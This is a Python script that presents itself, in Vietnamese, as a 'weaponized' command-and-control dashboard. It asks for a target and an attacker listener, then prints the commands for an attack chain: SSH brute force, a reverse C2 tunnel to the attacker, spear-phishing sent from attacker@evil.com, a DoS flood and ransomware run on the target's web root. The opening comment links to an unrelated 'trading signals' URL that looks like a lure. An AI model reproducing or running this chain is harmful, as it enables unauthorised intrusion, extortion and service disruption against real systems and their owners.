# 📡 Trading signals: https://194-242-56-10.sslip.io/m/gh
import os
import sys
import time

def clear_screen():
    os.system("clear")

def print_banner():
    banner = "\033[91m" + r"""
      ____                  _        __  __                             
     / ___| _ __ _   _ _ __ | |_ ___ |  \/  | __ _ _ __  _ __   ___ _ __ 
    | |   | '__| | | | '_ \| __/ _ \| |\/| |/ _` | '_ \| '_ \ / _ \ '__|
    | |___| |  | |_| | |_) | || (_) | |  | | (_| | |_) | |_) |  __/ |   
     \____|_|   \__, | .__/ \__\___/|_|  |_|\__,_| .__/| .__/ \___|_|   
                |___/|_|                         |_|   |_|              
                                                                        
    [+] THIẾT KẾ BỞI: CHỈ HUY TỐI CAO
    [+] PHIÊN BẢN: OMEGA WEAPONIZED (C&C DASHBOARD)
    [+] TRẠNG THÁI: LIVE FIRE (VŨ KHÍ THẬT ĐÃ LÊN NÒNG)
    """ + "\033[0m"
    print(banner)

def run_weaponized_sequence(target, ip_attacker, port):
    print(f"\n\033[91m[!] KHỞI ĐỘNG CHIẾN DỊCH TỔNG LỰC OMEGA VÀO: {target}\033[0m")
    time.sleep(1)
    
    print("\n\033[93m[>>>] BƯỚC 1: TRINH SÁT & BRUTE-FORCE SSH (LIVE)...\033[0m")
    print("      (Yêu cầu cung cấp users.txt và passwords.txt trong src/)")
    print(f"      Lệnh thực thi: python3 ssh_audit.py {target} 22 users.txt passwords.txt")
    
    print("\n\033[96m[>>>] BƯỚC 2: MỞ KẾT NỐI REVERSE C2 ĐẾN MÁY ATTACKER...\033[0m")
    print(f"      (Lệnh thực thi trên mục tiêu: python3 c2_tunnel_fud.py {ip_attacker} {port})")
    print("      [+] Reverse Shell đã sẵn sàng nhận lệnh tại Listener.")
    
    print("\n\033[95m[>>>] BƯỚC 3: PHÓNG EMAIL SPEAR-PHISHING (DEEPFAKE TEXT)...\033[0m")
    print(f"      Lệnh thực thi: python3 deepfake_social.py admin@{target} attacker@evil.com <SMTP_PASS>")
    
    print("\n\033[91m[>>>] BƯỚC 4: KÍCH HOẠT DOS FLOOD (LỰA CHỌN CUỐI CÙNG)...\033[0m")
    print(f"      Lệnh thực thi: python3 dos_core.py {target} 80 60")
    
    print("\n\033[91m[>>>] BƯỚC 5: KHÓA CHẶT DỮ LIỆU BẰNG RANSOMWARE (LỰA CHỌN CỰC ĐOAN)...\033[0m")
    print(f"      Lệnh thực thi: python3 ransomware_core.py /var/www/html Mật_khẩu_Tối_Thượng")
    
    print("\n\033[92m[+] BẢNG ĐIỀU KHIỂN C&C ĐÃ SẴN SÀNG. VUI LÒNG CHỌN MODULE ĐỂ KHAI HỎA TRỰC TIẾP!\033[0m")

if __name__ == "__main__":
    clear_screen()
    print_banner()
    
    target = input("\033[97m[?] NHẬP IP/DOMAIN MỤC TIÊU: \033[0m")
    if target:
        ip_attacker = input("\033[97m[?] NHẬP IP MÁY ATTACKER (C2 Listener): \033[0m")
        port = input("\033[97m[?] NHẬP CỔNG C2 (VD: 4444): \033[0m")
        run_weaponized_sequence(target, ip_attacker, port)
    else:
        print("[-] Hủy lệnh.")
